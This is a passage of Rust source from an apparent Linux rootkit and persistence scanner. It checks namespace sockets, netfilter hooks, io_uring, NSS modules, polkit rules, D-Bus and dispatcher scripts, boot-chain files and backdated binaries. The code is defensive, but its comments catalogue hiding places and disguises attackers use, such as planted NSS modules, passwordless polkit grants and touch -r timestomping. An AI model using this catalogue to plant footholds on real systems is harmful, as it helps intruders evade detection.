// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! The rootkit scan's third set of views (sys::rootscan, sys::hiding): where a foothold hides
//! outside the init namespace and the usual startup files.
//!
//! | Check | The views | What it catches | Reference |
//! |---|---|---|---|
//! | Namespace sockets | each network namespace's /proc/PID/net vs `ss` run inside it (nsenter) | a seq_show hook hiding a socket inside a container's namespace, which the init namespace's comparison never sees | proc_net; ATT&CK T1014 |
//! | Netfilter hooks | `nft list hooks`: each hook's function and its [module] vs /proc/modules | a module that hid from the module list but still filters packets (a magic-packet backdoor's hook) | nftables `list hooks`; ATT&CK T1014, T1205 |
//! | io_uring | anon_inode:[io_uring] descriptors and iou-sqp/iou-wrk threads, by program | system calls made through io_uring don't pass the hooks syscall-watching tools use (ARMO's Curing) | ARMO (Curing, 2025) |
//! | NSS modules | the services nsswitch.conf names, as libnss_NAME.so.2, against the package database | a module every user, group and host lookup loads, in sshd, sudo and login | nsswitch.conf(5), glibc nss/nss_module.c; no public in-the-wild report: a threat-model check (ATT&CK T1556) |
//! | polkit | rules.d .rules returning polkit.Result.YES and .pkla files with Result*=yes, no package installed | a rule that lets anyone (or a planted user) act as root without a password | polkit(8), pklocalauthority(8); Elastic Security Labs, The Grand Finale on Linux Persistence; ATT&CK T1548 |
//! | D-Bus services, NetworkManager dispatcher | system-services/*.service (Exec=, the file) and dispatcher.d scripts, against the package database | a service D-Bus starts as root on demand; a script run as root on every network change | D-Bus specification; Elastic Security Labs (Grand Finale); ATT&CK T1543, T1546 |
//! | Boot chain | init= and rdinit= on the kernel command line and in GRUB's defaults; grub.d, initramfs-tools and dracut files no package installed | a different first program, or code run while the initramfs is built or at boot | kernel-parameters.txt, init/main.c; Elastic Security Labs (Grand Finale: GRUB, dracut); ATT&CK T1542, T1037 |
//! | Unpackaged programs | regular files in the program directories no package installed; birth time (statx) after the modification time | a dropped tool, and one made to look old (touch -r) | statx(2); ATT&CK T1036.005, T1070.006 |
//!
//! Each package check needs the package database (dpkg, rpm or pacman); without one it says so.

use std::collections::{BTreeMap, BTreeSet};

use crate::security::Ctx;
use crate::sys::fds;
use crate::sys::preload::{raw, Hit, Level};
use crate::sys::rootscan::unchecked;

/// A file read with a direct system call, as text.
fn read(ctx: &Ctx, path: &str) -> Option<String> {
    raw::read_file(&ctx.root.p(path)).map(|b| String::from_utf8_lossy(&b).into_owned())
}

/// The numeric names under /proc.
fn pids(ctx: &Ctx) -> Vec<u32> {
    raw::list_dir(&ctx.root.p("/proc")).unwrap_or_default().into_iter().filter_map(|n| n.parse().ok()).collect()
}

/// Whether no package installed `path`: Some(true) unowned, Some(false) owned, None when there
/// is no package database to ask.
fn unowned(ctx: &Ctx, path: &str) -> Option<bool> {
    ctx.owner(path).map(|o| o.is_none())
}

// ------------------------------------------------------------------------------- namespace sockets

/// Every local TCP and UDP port a namespace's /proc/PID/net lists.
fn ns_ports(ctx: &Ctx, pid: u32) -> Option<BTreeSet<(&'static str, u16)>> {
    let mut v = BTreeSet::new();
    let mut any = false;
    for (proto, file) in [("tcp", "tcp"), ("tcp", "tcp6"), ("udp", "udp"), ("udp", "udp6")] {
        if let Some(t) = read(ctx, &format!("/proc/{pid}/net/{file}")) {
            any = true;
            v.extend(crate::sys::rootscan::proc_ports(proto, &t));
        }
    }
    any.then_some(v)
}

/// The network namespaces besides the scan's own, one process in each: (namespace, pid).
fn other_netns(ctx: &Ctx) -> BTreeMap<String, u32> {
    let ns_of = |pid: &str| std::fs::read_link(ctx.root.p(&format!("/proc/{pid}/ns/net"))).ok().map(|p| p.to_string_lossy().into_owned());
    let own = ns_of("self");
    let mut m = BTreeMap::new();
    for pid in pids(ctx) {
        if let Some(ns) = ns_of(&pid.to_string())
            && Some(&ns) != own.as_ref()
        {
            m.entry(ns).or_insert(pid);
        }
    }
    m
}

/// At most this many namespaces are compared (a host running hundreds of containers).
const MAX_NETNS: usize = 64;

/// Sockets netlink reports inside a network namespace and that namespace's /proc/net doesn't:
/// `ss` run in the namespace with nsenter, /proc/PID/net read directly; asked twice.
pub fn netns_sockets(ctx: &Ctx) -> (Vec<Hit>, String) {
    let spaces = other_netns(ctx);
    if spaces.is_empty() {
        return (Vec::new(), "no network namespace besides the scan's own".into());
    }
    if !ctx.have("nsenter") || !ctx.have("ss") {
        return unchecked(format!("{} other network namespaces; nsenter or ss isn't installed", spaces.len()));
    }
    let mut hits = Vec::new();
    let mut looked = 0;
    for (ns, pid) in spaces.iter().take(MAX_NETNS) {
        let pid_s = pid.to_string();
        let round = || -> Option<Vec<(&'static str, u16)>> {
            let proc = ns_ports(ctx, *pid)?;
            // run anew each round: Ctx::cmd keeps the first answer for the whole audit
            let argv = ["nsenter", "-t", pid_s.as_str(), "-n", "ss", "-tuanH"];
            let o = if ctx.is_fake() { ctx.cmd(&argv) } else { crate::util::run(&argv) };
            if !o.ok() {
                return None;
            }
            Some(crate::sys::rootscan::ss_ports(&o.out).difference(&proc).copied().collect())
        };
        let (Some(a), Some(b)) = (round(), round()) else { continue };
        looked += 1;
        let who = crate::sys::rootscan::comm_of(ctx, *pid);
        for (proto, port) in a.into_iter().filter(|x| b.contains(x)) {
            hits.push(Hit::new(Level::Alert, "hidden socket", format!("{proto} port {port}"), format!("in the network namespace of PID {pid} {who} ({ns}): netlink reports it, that namespace's /proc/net doesn't"), "A hook on the /proc/net seq_show functions hides it from netstat and /proc inside the namespace (ATT&CK T1014). nsenter -t PID -n ss -tuanp names the program."));
        }
    }
    if looked == 0 {
        return unchecked(format!("{} other network namespaces, and none could be entered", spaces.len()));
    }
    let more = if spaces.len() > MAX_NETNS { format!(" (the first {MAX_NETNS} of {})", spaces.len()) } else { String::new() };
    (hits, format!("{looked} other network namespaces compared{more}: /proc/PID/net vs ss inside each, twice"))
}

// ------------------------------------------------------------------------------- netfilter hooks

/// One netfilter hook from `nft list hooks`: its family, hook point, priority, function and the
/// module the function is in (empty when built in).
#[derive(Clone, Debug, PartialEq)]
pub struct NfHook {
    pub family: String,
    pub hook: String,
    pub priority: String,
    pub func: String,
    pub module: String,
}

/// `nft list hooks` text: "family ip {", "hook prerouting {", then one line a function:
/// "-0000000300 iptable_raw_hook [iptable_raw]" (priority, function, module in brackets).
pub fn parse_nft_hooks(text: &str) -> Vec<NfHook> {
    let (mut family, mut hook) = (String::new(), String::new());
    let mut v = Vec::new();
    for l in text.lines() {
        let t = l.trim();
        if let Some(r) = t.strip_prefix("family ") {
            family = r.trim_end_matches('{').trim().to_string();
        } else if let Some(r) = t.strip_prefix("hook ") {
            hook = r.trim_end_matches('{').trim().to_string();
        } else if let Some(first) = t.split_whitespace().next()
            && (first.starts_with('-') || first.starts_with('+') || first.chars().all(|c| c.is_ascii_digit()))
            && first.len() > 1
        {
            let w: Vec<&str> = t.split_whitespace().collect();
            let func = w.get(1).copied().unwrap_or("").to_string();
            let module = w.iter().skip(2).find_map(|x| x.strip_prefix('[').and_then(|x| x.strip_suffix(']'))).unwrap_or("").to_string();
            if !func.is_empty() {
                v.push(NfHook { family: family.clone(), hook: hook.clone(), priority: first.to_string(), func: crate::util::sanitize(&func), module: crate::util::sanitize(&module) });
            }
        }
    }
    v
}

/// Netfilter hooks whose function is in a module /proc/modules doesn't list: the module hid
/// from the list and still sees every packet at that hook.
pub fn nft_hooks(ctx: &Ctx) -> (Vec<Hit>, String) {
    if !ctx.have("nft") {
        return unchecked("nft isn't installed");
    }
    let o = ctx.cmd(&["nft", "list", "hooks"]);
    if !o.ok() {
        return unchecked(format!("nft list hooks failed (nftables 1.0.1 or later and root needed): {}", o.err.lines().next().unwrap_or("").trim()));
    }
    let hooks = parse_nft_hooks(&o.out);
    let listed: BTreeSet<String> = read(ctx, "/proc/modules").unwrap_or_default().lines().filter_map(|l| l.split_whitespace().next().map(str::to_string)).collect();
    let mods: BTreeSet<&str> = hooks.iter().map(|h| h.module.as_str()).filter(|m| !m.is_empty()).collect();
    let mut hits = Vec::new();
    for m in &mods {
        if listed.contains(*m) {
            continue;
        }
        let at: Vec<String> = hooks.iter().filter(|h| h.module == *m).map(|h| format!("{} {} {}", h.family, h.hook, h.func)).collect();
        hits.push(Hit::new(Level::Alert, "netfilter hook", *m, format!("hooks packets ({}); /proc/modules doesn't list the module", at.join(", ")), "A module that took itself off the module list but left a netfilter hook still sees, and can act on, every packet at that point: how kernel backdoors wait for a magic packet (ATT&CK T1014, T1205)."));
    }
    (hits, format!("{} netfilter hooks, {} from modules", hooks.len(), mods.len()))
}

// ------------------------------------------------------------------------------- io_uring

/// Processes using io_uring: descriptors to anon_inode:[io_uring], a thread's own ones among them, and threads named iou-sqp-
/// or iou-wrk-. Inventory; a review when no package installed the program.
pub fn io_uring(ctx: &Ctx) -> (Vec<Hit>, String) {
    let mut hits = Vec::new();
    let mut users = Vec::new();
    for pid in pids(ctx) {
        // (a thread with files of its own began with a copy of the process's)
        let mut by: BTreeMap<u32, usize> = BTreeMap::new();
        fds::each(&ctx.root.p("/proc"), pid, |o| *by.entry(o.task).or_default() += usize::from(o.what.as_os_str() == fds::RING));
        let rings = by.into_values().max().unwrap_or(0);
        let pollers = ctx.list(&format!("/proc/{pid}/task")).iter().filter(|t| read(ctx, &format!("/proc/{pid}/task/{t}/comm")).is_some_and(|c| c.starts_with("iou-sqp-"))).count();
        if rings == 0 && pollers == 0 {
            continue;
        }
        let exe = std::fs::read_link(ctx.root.p(&format!("/proc/{pid}/exe"))).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        let comm = crate::sys::rootscan::comm_of(ctx, pid);
        users.push(format!("{comm}[{pid}]"));
        let path = exe.trim_end_matches(" (deleted)");
        let packaged = if path.is_empty() || path.starts_with("/memfd:") { Some(false) } else { unowned(ctx, path).map(|u| !u) };
        let what = format!("{rings} io_uring instance(s){}, {exe}", if pollers > 0 { format!(", {pollers} SQPOLL thread(s)") } else { String::new() });
        if packaged == Some(false) {
            hits.push(Hit::new(Level::Review, "io_uring", format!("PID {pid} {comm}"), format!("{what}; no package installed this program"), "System calls made through io_uring don't pass the hooks that syscall-watching tools (Falco, many EDRs) rely on: ARMO's Curing works this way. Databases and QEMU use it too; an unpackaged program deserves a look."));
        } else {
            hits.push(Hit::new(Level::Info, "io_uring", format!("PID {pid} {comm}"), what, "Uses io_uring (databases, QEMU, newer servers do)."));
        }
    }
    let s = if users.is_empty() { "no process uses io_uring".to_string() } else { format!("{} process(es) use io_uring: {}", users.len(), users.join(", ")) };
    (hits, s)
}

// ------------------------------------------------------------------------------- NSS

/// The services nsswitch.conf names ("passwd: files systemd [NOTFOUND=return] sss"), each with
/// the databases that name it.
pub fn nss_services(conf: &str) -> BTreeMap<String, Vec<String>> {
    let mut m: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for l in conf.lines() {
        let l = l.split('#').next().unwrap_or("").trim();
        let Some((db, rest)) = l.split_once(':') else { continue };
        for s in rest.split_whitespace().filter(|w| !w.starts_with('[')) {
            if s.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-') {
                m.entry(s.to_string()).or_default().push(db.trim().to_string());
            }
        }
    }
    m
}

/// The library directories glibc loads NSS modules from: the plain ones and the multiarch
/// ones (x86_64-linux-gnu ...).
fn lib_dirs(ctx: &Ctx) -> Vec<String> {
    let mut v: Vec<String> = ["/lib", "/lib64", "/usr/lib", "/usr/lib64"].iter().map(|s| s.to_string()).collect();
    for base in ["/lib", "/usr/lib"] {
        for d in ctx.list(base).into_iter().filter(|d| d.ends_with("-linux-gnu") || d.ends_with("-linux-gnueabihf")) {
            v.push(format!("{base}/{d}"));
        }
    }
    v
}

/// NSS modules no package installed: the ones nsswitch.conf names (an alert: sshd, sudo and
/// login load them for every user lookup), and other libnss_*.so.2 files (a review).
pub fn nss(ctx: &Ctx) -> (Vec<Hit>, String) {
    let services = nss_services(&ctx.file("/etc/nsswitch.conf").unwrap_or_default());
    let dirs = lib_dirs(ctx);
    let mut files: BTreeMap<String, String> = BTreeMap::new();
    for d in &dirs {
        for n in ctx.list(d).into_iter().filter(|n| n.starts_with("libnss_") && n.contains(".so")) {
            let real = std::fs::canonicalize(ctx.root.p(&format!("{d}/{n}"))).ok().and_then(|c| c.strip_prefix(&ctx.root.0).ok().map(|r| format!("/{}", r.to_string_lossy())));
            if let Some(r) = real {
                files.entry(r).or_insert(n);
            }
        }
    }
    let Some(_) = ctx.owner("/usr/bin/ls") else { return (Vec::new(), format!("{} NSS services named; no package database to check their files against", services.len())) };
    let mut hits = Vec::new();
    for (path, name) in &files {
        if unowned(ctx, path) != Some(true) {
            continue;
        }
        let service = name.trim_start_matches("libnss_").split(".so").next().unwrap_or("");
        match services.get(service) {
            Some(dbs) => hits.push(Hit::new(Level::Alert, "nss", path, format!("NSS module {service}, named in nsswitch.conf for {}; no package installed it", dbs.join(", ")), "Every program that looks up a user, group or host loads this library: sshd, sudo and login among them, as root. A planted NSS module is a credential hook and a backdoor (ATT&CK T1556). Compare with what the package that should provide it ships.")),
            None => hits.push(Hit::new(Level::Review, "nss", path, format!("NSS module {service}; no package installed it (nsswitch.conf doesn't name it)"), "Loaded only if nsswitch.conf names it; a planted one waits for that line (ATT&CK T1556).")),
        }
    }
    (hits, format!("{} NSS services named, {} libnss modules in {} directories", services.len(), files.len(), dirs.len()))
}

// ------------------------------------------------------------------------------- polkit

/// Whether a polkit rules file grants without a password, and whether it does so for anyone
/// (no condition on the subject).
pub fn polkit_grants(text: &str) -> Option<bool> {
    if !text.contains("polkit.Result.YES") {
        return None;
    }
    let conditioned = text.contains("subject.") || text.contains("isInGroup") || text.contains("subject[");
    Some(!conditioned)
}

/// A .pkla file's grant: Some(true) when it says yes for any user (unix-user:*).
pub fn pkla_grants(text: &str) -> Option<bool> {
    let yes = text.lines().any(|l| {
        let l = l.trim().to_ascii_lowercase().replace(' ', "");
        (l.starts_with("resultany=") || l.starts_with("resultactive=") || l.starts_with("resultinactive=")) && l.ends_with("=yes")
    });
    if !yes {
        return None;
    }
    Some(text.lines().any(|l| l.replace(' ', "").contains("Identity=unix-user:*")))
}

/// polkit rules and .pkla files that grant without a password: an alert when they do so for
/// anyone, a review when no package installed one that grants to some.
pub fn polkit(ctx: &Ctx) -> (Vec<Hit>, String) {
    let mut files = Vec::new();
    // polkit 126 also reads /run and /usr/local/share
    for d in ["/etc/polkit-1/rules.d", "/run/polkit-1/rules.d", "/usr/local/share/polkit-1/rules.d", "/usr/share/polkit-1/rules.d"] {
        files.extend(ctx.list(d).into_iter().filter(|n| n.ends_with(".rules")).map(|n| (format!("{d}/{n}"), false)));
    }
    let mut dirs = vec!["/etc/polkit-1/localauthority".to_string(), "/var/lib/polkit-1/localauthority".to_string()];
    while let Some(d) = dirs.pop() {
        for n in ctx.list(&d) {
            let p = format!("{d}/{n}");
            if ctx.root.p(&p).is_dir() {
                if dirs.len() < 64 {
                    dirs.push(p);
                }
            } else if n.ends_with(".pkla") {
                files.push((p, true));
            }
        }
    }
    let mut hits = Vec::new();
    for (f, pkla) in &files {
        let text = ctx.file(f).unwrap_or_default();
        let grant = if *pkla { pkla_grants(&text) } else { polkit_grants(&text) };
        let Some(anyone) = grant else { continue };
        // a package's own rule is its vendor's policy (some let everyone suspend, say)
        let owner = unowned(ctx, f);
        if owner == Some(false) {
            continue;
        }
        if anyone {
            let level = if owner == Some(true) { Level::Alert } else { Level::Review };
            hits.push(Hit::new(level, "polkit", f, format!("grants without a password to any user{}", if owner == Some(true) { "; no package installed it" } else { "" }), "polkit lets the actions this file covers (managing services, mounting disks, running pkexec) go ahead for anyone, without authentication: a privilege-escalation foothold (ATT&CK T1548; Elastic Security Labs, The Grand Finale on Linux Persistence)."));
        } else {
            hits.push(Hit::new(Level::Review, "polkit", f, "grants some users or groups actions without a password; no package installed it", "Local rules like this are common (let a group manage NetworkManager); one nobody remembers writing is a foothold (ATT&CK T1548)."));
        }
    }
    (hits, format!("{} polkit rules and .pkla files", files.len()))
}

// ------------------------------------------------------------------------------- D-Bus

/// A D-Bus service file's Exec= and User=.
pub fn dbus_service(text: &str) -> (String, String) {
    let get = |k: &str| text.lines().find_map(|l| l.trim().strip_prefix(k).map(|v| v.trim().to_string())).unwrap_or_default();
    (get("Exec="), get("User="))
}

/// D-Bus system services: a service file no package installed, or one that runs a program in
/// a temporary or dotted directory, or a program no package installed.
pub fn dbus(ctx: &Ctx) -> (Vec<Hit>, String) {
    let mut n = 0;
    let mut hits = Vec::new();
    // the specification's order of precedence (/lib is deprecated)
    for d in ["/etc/dbus-1/system-services", "/run/dbus-1/system-services", "/usr/local/share/dbus-1/system-services", "/usr/share/dbus-1/system-services", "/lib/dbus-1/system-services"] {
        for f in ctx.list(d).into_iter().filter(|f| f.ends_with(".service")) {
            n += 1;
            let path = format!("{d}/{f}");
            let (exec, user) = dbus_service(&ctx.file(&path).unwrap_or_default());
            let prog = exec.split_whitespace().next().unwrap_or("").to_string();
            let temp = ["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"].iter().any(|t| prog.starts_with(t)) || prog.split('/').any(|c| c.len() > 1 && c.starts_with('.') && c != "..");
            let as_user = if user.is_empty() { "root".to_string() } else { user.clone() };
            if temp {
                hits.push(Hit::new(Level::Alert, "dbus", &path, format!("starts {prog} as {as_user}, from a temporary or hidden directory"), "D-Bus starts a system service on the first message to its name, as the User= given (root when none): a planted service file is persistence any local program can trigger (ATT&CK T1543)."));
                continue;
            }
            let file_unowned = unowned(ctx, &path) == Some(true);
            let prog_unowned = prog.starts_with('/') && ctx.root.p(&prog).exists() && unowned(ctx, &prog) == Some(true);
            if file_unowned || prog_unowned {
                let what = match (file_unowned, prog_unowned) {
                    (true, true) => format!("starts {prog} as {as_user}; no package installed the service file or the program"),
                    (true, false) => format!("starts {prog} as {as_user}; no package installed the service file"),
                    _ => format!("starts {prog} as {as_user}; no package installed the program"),
                };
                hits.push(Hit::new(Level::Review, "dbus", &path, what, "D-Bus starts a system service on the first message to its name, as the User= given (root when none). Software installed by hand does this too; one nobody installed is persistence any local program can trigger (ATT&CK T1543)."));
            }
        }
    }
    // NetworkManager runs every script in dispatcher.d as root on each network event
    let mut scripts = 0;
    for d in ["/etc/NetworkManager/dispatcher.d", "/etc/NetworkManager/dispatcher.d/pre-up.d", "/etc/NetworkManager/dispatcher.d/pre-down.d", "/etc/NetworkManager/dispatcher.d/no-wait.d"] {
        for f in ctx.list(d) {
            let path = format!("{d}/{f}");
            if !ctx.root.p(&path).is_file() {
                continue;
            }
            scripts += 1;
            if unowned(ctx, &path) == Some(true) {
                hits.push(Hit::new(Level::Review, "dispatcher", &path, "NetworkManager runs it as root on every network change; no package installed it", "Dispatcher scripts run as root whenever an interface goes up or down: persistence that fires on its own (Elastic Security Labs, The Grand Finale on Linux Persistence; ATT&CK T1546). Administrators write these too."));
            }
        }
    }
    (hits, format!("{n} D-Bus system service files, {scripts} NetworkManager dispatcher scripts"))
}

// ------------------------------------------------------------------------------- the boot chain

/// The first programs the kernel and the initramfs run by default, and the usual targets.
const INITS: [&str; 8] = ["/sbin/init", "/init", "/lib/systemd/systemd", "/usr/lib/systemd/systemd", "/usr/sbin/init", "/bin/init", "/etc/init", "/usr/bin/init"];

/// init= and rdinit= in a kernel command line.
pub fn init_args(cmdline: &str) -> Vec<(String, String)> {
    cmdline.split_whitespace().filter_map(|w| w.split_once('=')).filter(|(k, _)| *k == "init" || *k == "rdinit").map(|(k, v)| (k.to_string(), v.trim_matches('"').to_string())).collect()
}

/// The boot chain: the first program the kernel runs (init=, rdinit=, now and in GRUB's
/// defaults), and grub.d, initramfs-tools and dracut files no package installed.
pub fn boot_chain(ctx: &Ctx) -> (Vec<Hit>, String) {
    let mut hits = Vec::new();
    let mut sources = vec![("the running kernel's command line".to_string(), ctx.file("/proc/cmdline").unwrap_or_default())];
    let mut grub_files = vec!["/etc/default/grub".to_string()];
    grub_files.extend(ctx.list("/etc/default/grub.d").into_iter().filter(|n| n.ends_with(".cfg")).map(|n| format!("/etc/default/grub.d/{n}")));
    for g in &grub_files {
        if let Some(t) = ctx.file(g) {
            let lines: String = t.lines().filter(|l| l.trim_start().starts_with("GRUB_CMDLINE_LINUX")).collect::<Vec<_>>().join(" ");
            sources.push((g.clone(), lines.replace(['"', '\''], " ")));
        }
    }
    for (src, text) in &sources {
        for (k, v) in init_args(text) {
            if INITS.contains(&v.as_str()) {
                continue;
            }
            let shell = ["/bin/sh", "/bin/bash", "/usr/bin/bash", "/usr/bin/sh"].contains(&v.as_str());
            let level = if shell { Level::Review } else { Level::Alert };
            let why = if shell { "A shell as the first program is a rescue boot: whoever has the console is root with no password. Fine while repairing; not left in place." } else { "The kernel runs this program as PID 1 (init=) or from the initramfs (rdinit=) before anything else: whatever it is runs first, as root, every boot (ATT&CK T1542, T1037)." };
            hits.push(Hit::new(level, "boot", src, format!("{k}={v}"), why));
        }
    }
    // files run as root when the initramfs or the GRUB menu is built, or early at boot
    let mut looked = 0;
    let mut check = |path: &str, why: &str, hits: &mut Vec<Hit>| {
        looked += 1;
        if unowned(ctx, path) == Some(true) {
            hits.push(Hit::new(Level::Review, "boot", path, "no package installed it", why));
        }
    };
    for n in ctx.list("/etc/grub.d") {
        // 40_custom and 41_custom are the places meant for local entries
        if n == "40_custom" || n == "41_custom" || n == "README" {
            continue;
        }
        check(&format!("/etc/grub.d/{n}"), "update-grub runs every script in /etc/grub.d as root to build the boot menu; a planted one can add a kernel argument or a boot entry (ATT&CK T1542).", &mut hits);
    }
    for d in ["/etc/initramfs-tools/hooks", "/usr/share/initramfs-tools/hooks"] {
        for n in ctx.list(d) {
            check(&format!("{d}/{n}"), "update-initramfs runs initramfs-tools hooks as root and copies what they add into the initramfs, which runs before the root file system is mounted (ATT&CK T1542, T1037).", &mut hits);
        }
    }
    let mut stack = vec!["/etc/initramfs-tools/scripts".to_string(), "/usr/share/initramfs-tools/scripts".to_string()];
    while let Some(d) = stack.pop() {
        for n in ctx.list(&d) {
            let p = format!("{d}/{n}");
            if ctx.root.p(&p).is_dir() {
                if stack.len() < 64 {
                    stack.push(p);
                }
            } else if !n.ends_with("ORDER") {
                check(&p, "initramfs-tools scripts run inside the initramfs at every boot, as root, before the system's own startup (ATT&CK T1037).", &mut hits);
            }
        }
    }
    for base in ["/usr/lib/dracut/modules.d", "/etc/dracut/modules.d"] {
        for m in ctx.list(base) {
            for n in ctx.list(&format!("{base}/{m}")) {
                check(&format!("{base}/{m}/{n}"), "dracut runs module-setup.sh as root when it builds the initramfs, and the module's scripts run in it at boot (ATT&CK T1542, T1037).", &mut hits);
            }
        }
    }
    (hits, format!("init= and rdinit= in {} place(s); {looked} grub.d, initramfs-tools and dracut files", sources.len()))
}

// ------------------------------------------------------------------------------- unpackaged programs

/// A file's birth and modification times (statx), when the file system records a birth time.
fn btime_mtime(p: &std::path::Path) -> Option<(i64, i64)> {
    use std::os::unix::ffi::OsStrExt;
    let c = std::ffi::CString::new(p.as_os_str().as_bytes()).ok()?;
    // SAFETY: a zeroed statx the call fills; the path is NUL-terminated. The system call
    // directly: glibc has a statx() wrapper only from 2.28, and the portable build targets 2.17.
    let mut s: libc::statx = unsafe { std::mem::zeroed() };
    let r = unsafe { libc::syscall(libc::SYS_statx, libc::AT_FDCWD, c.as_ptr(), libc::AT_SYMLINK_NOFOLLOW, libc::STATX_BTIME | libc::STATX_MTIME, &mut s as *mut libc::statx) };
    (r == 0 && s.stx_mask & libc::STATX_BTIME != 0).then_some((s.stx_btime.tv_sec, s.stx_mtime.tv_sec))
}

/// The directories programs run from.
const BIN_DIRS: [&str; 4] = ["/usr/bin", "/usr/sbin", "/bin", "/sbin"];

/// Whether a file was backdated: created more than a day after the system was laid down
/// (`laid`, the earliest birth time in the program directories), with a modification time from
/// before then. Files that came with the system, from an installer, a cloud image or a container
/// layer, were all born when it was laid down, with their package's older times, so they don't
/// count; a tool dropped later and given an old time (touch -r, touch -d) does.
pub fn backdated(btime: i64, mtime: i64, laid: i64) -> bool {
    btime > laid + 86_400 && mtime < laid
}

/// Whether a program is only the notice that Ubuntu's minimized images put in place of man(1): a script of
/// echo lines, read to its end, since anything could be hidden behind the first of them.
fn minimized_notice(text: &str) -> bool {
    let mut l = text.lines();
    let says = |l: &str| l.strip_prefix("echo \"").and_then(|r| r.strip_suffix('"')).is_some_and(|s| s.chars().all(|c| c.is_ascii_alphanumeric() || " ,.'-".contains(c)));
    l.next() == Some("#!/bin/sh") && l.clone().next().is_some_and(|l| l.starts_with("echo \"This system has been minimized ")) && l.all(says)
}

/// Regular files in the program directories that no package installed: a review; an alert when
/// set-user-ID, or when backdated (see [`backdated`]: a birth time can't be set from userspace,
/// utimensat sets only the access and modification times).
pub fn unpackaged(ctx: &Ctx) -> (Vec<Hit>, String) {
    use std::os::unix::fs::MetadataExt;
    if ctx.owner("/usr/bin/ls").is_none() {
        return (Vec::new(), "no package database to check against".into());
    }
    let mut seen = BTreeSet::new();
    // every regular file: (path, set-user-ID, birth and modification times), and the unowned ones
    let mut all: Vec<(String, bool, Option<(i64, i64)>)> = Vec::new();
    for d in BIN_DIRS {
        // /bin and /sbin are links to /usr on merged systems: read each real directory once
        let real = std::fs::canonicalize(ctx.root.p(d)).unwrap_or_else(|_| ctx.root.p(d));
        if !seen.insert(real) {
            continue;
        }
        for n in ctx.list(d) {
            let p = format!("{d}/{n}");
            let Ok(m) = std::fs::symlink_metadata(ctx.root.p(&p)) else { continue };
            if m.is_file() {
                all.push((p.clone(), m.mode() & 0o4000 != 0, btime_mtime(&ctx.root.p(&p))));
            }
        }
    }
    // when the system was laid down: the earliest birth among them
    let laid = all.iter().filter_map(|(_, _, t)| t.map(|(b, _)| b)).min();
    let (mut hits, mut odd) = (Vec::new(), 0);
    for (p, suid, times) in &all {
        if unowned(ctx, p) != Some(true) || (!suid && p.ends_with("/man") && ctx.file(p).is_some_and(|t| minimized_notice(&t))) {
            continue;
        }
        odd += 1;
        let stomped = match (times, laid) {
            (Some((b, mt)), Some(l)) if backdated(*b, *mt, l) => Some((*b, *mt)),
            _ => None,
        };
        let (level, what, why) = if let Some((b, mt)) = stomped {
            (Level::Alert, format!("no package installed it; created {} but dated {}, before the system was laid down ({}){}", crate::util::fmt_local(b), crate::util::fmt_local(mt), crate::util::fmt_local(laid.unwrap_or(0)), if *suid { "; set-user-ID" } else { "" }), "Dropped after the system was installed and dated to look as if it came with it (touch -r or -d; a copy that kept its times, cp -p or rsync -a, looks the same). The birth time can't be set from userspace (statx(2); ATT&CK T1070.006, T1036.005).")
        } else if *suid {
            (Level::Alert, "no package installed it, and it is set-user-ID".to_string(), "Anyone who runs it runs it as its owner: a set-user-ID program nobody installed is a planted way back to root (ATT&CK T1548.001).")
        } else {
            (Level::Review, "no package installed it".to_string(), "A program dropped among the system's own: software installed by hand and some image builders do this too, so does an attacker's tool named to blend in (ATT&CK T1036.005).")
        };
        hits.push(Hit::new(level, "unpackaged", p, what, why));
    }
    let when = laid.map(|l| format!("; laid down {}", crate::util::fmt_local(l))).unwrap_or_default();
    (hits, format!("{} files in the program directories, {odd} that no package installed{when}", all.len()))
}

// ------------------------------------------------------------------------------- hooks

/// What every hook here is: code something else runs as root, on its own schedule.
const HOOK_NOTE: &str = "It runs as root whenever its host program does (package updates, the daily log rotation, sleep, any Python program or sudo), with nothing in cron or systemd: a quiet place to stay (ATT&CK T1546.016, T1546.018). Software installed by hand does this too.";

/// Who brought the file a hook's command is in.
#[derive(Clone, Copy, PartialEq)]
enum From {
    /// A package.
    Package,
    /// An administrator, as files of its kind often are.
    Admin,
    /// Nobody known.
    Nobody,
}

/// A command a hook runs: an alert when it has the shape of an intruder's or runs a program no
/// package installed from a package directory; a review when no package brought the hook, or a
/// package's file runs a program from nowhere: a line somebody added leaves the file its owner.
fn hook(ctx: &Ctx, hits: &mut Vec<Hit>, place: &str, cmd: &str, from: From) {
    let shown = crate::util::ellipsize(cmd, 160);
    let (strong, _) = crate::security::persist::exec_signs(cmd);
    if !strong.is_empty() {
        hits.push(Hit::new(Level::Alert, "hook", place, format!("runs {shown}: {}", strong.join("; ")), HOOK_NOTE));
    } else if let Some(p) = crate::security::persist::unowned_program(ctx, cmd) {
        hits.push(Hit::new(Level::Alert, "hook", place, format!("runs {shown}: {p} is in a package directory, but no package installed it"), HOOK_NOTE));
    } else if from == From::Nobody {
        hits.push(Hit::new(Level::Review, "hook", place, format!("runs {shown}; no package installed this hook"), HOOK_NOTE));
    } else if from == From::Package
        && let Some(p) = crate::sys::suspect::programs(cmd).into_iter().find(|p| ctx.root.p(p).is_file() && unowned(ctx, p) == Some(true))
    {
        hits.push(Hit::new(Level::Review, "hook", place, format!("runs {shown}: the file is a package's, {p} isn't"), HOOK_NOTE));
    }
}

/// The commands of apt's hooks in `apt-config dump` (apt.conf(5): DPkg::Pre-Invoke, Post-Invoke,
/// Pre-Install-Pkgs, APT::Update::Pre-Invoke, Post-Invoke, Post-Invoke-Success and
/// Post-Invoke-Stats; AptCli::Hooks::Install, Upgrade and Search, apt's json-hooks-protocol.md).
pub fn apt_hooks(dump: &str) -> Vec<String> {
    dump.lines()
        .filter_map(|l| l.trim_end().trim_end_matches(';').split_once(" \""))
        .filter(|(k, _)| {
            let k = k.to_ascii_lowercase();
            k.contains("aptcli::hooks::") || ["::pre-invoke", "::post-invoke", "::post-invoke-success", "::post-invoke-stats", "::pre-install-pkgs"].iter().any(|h| k.trim_end_matches(':').ends_with(h))
        })
        .map(|(_, v)| v.strip_suffix('"').unwrap_or(v).to_string())
        .filter(|v| !v.trim().is_empty())
        .collect()
}

/// The commands dpkg.cfg runs around dpkg (dpkg(1): --pre-invoke, --post-invoke,
/// --status-logger; in the file without the dashes).
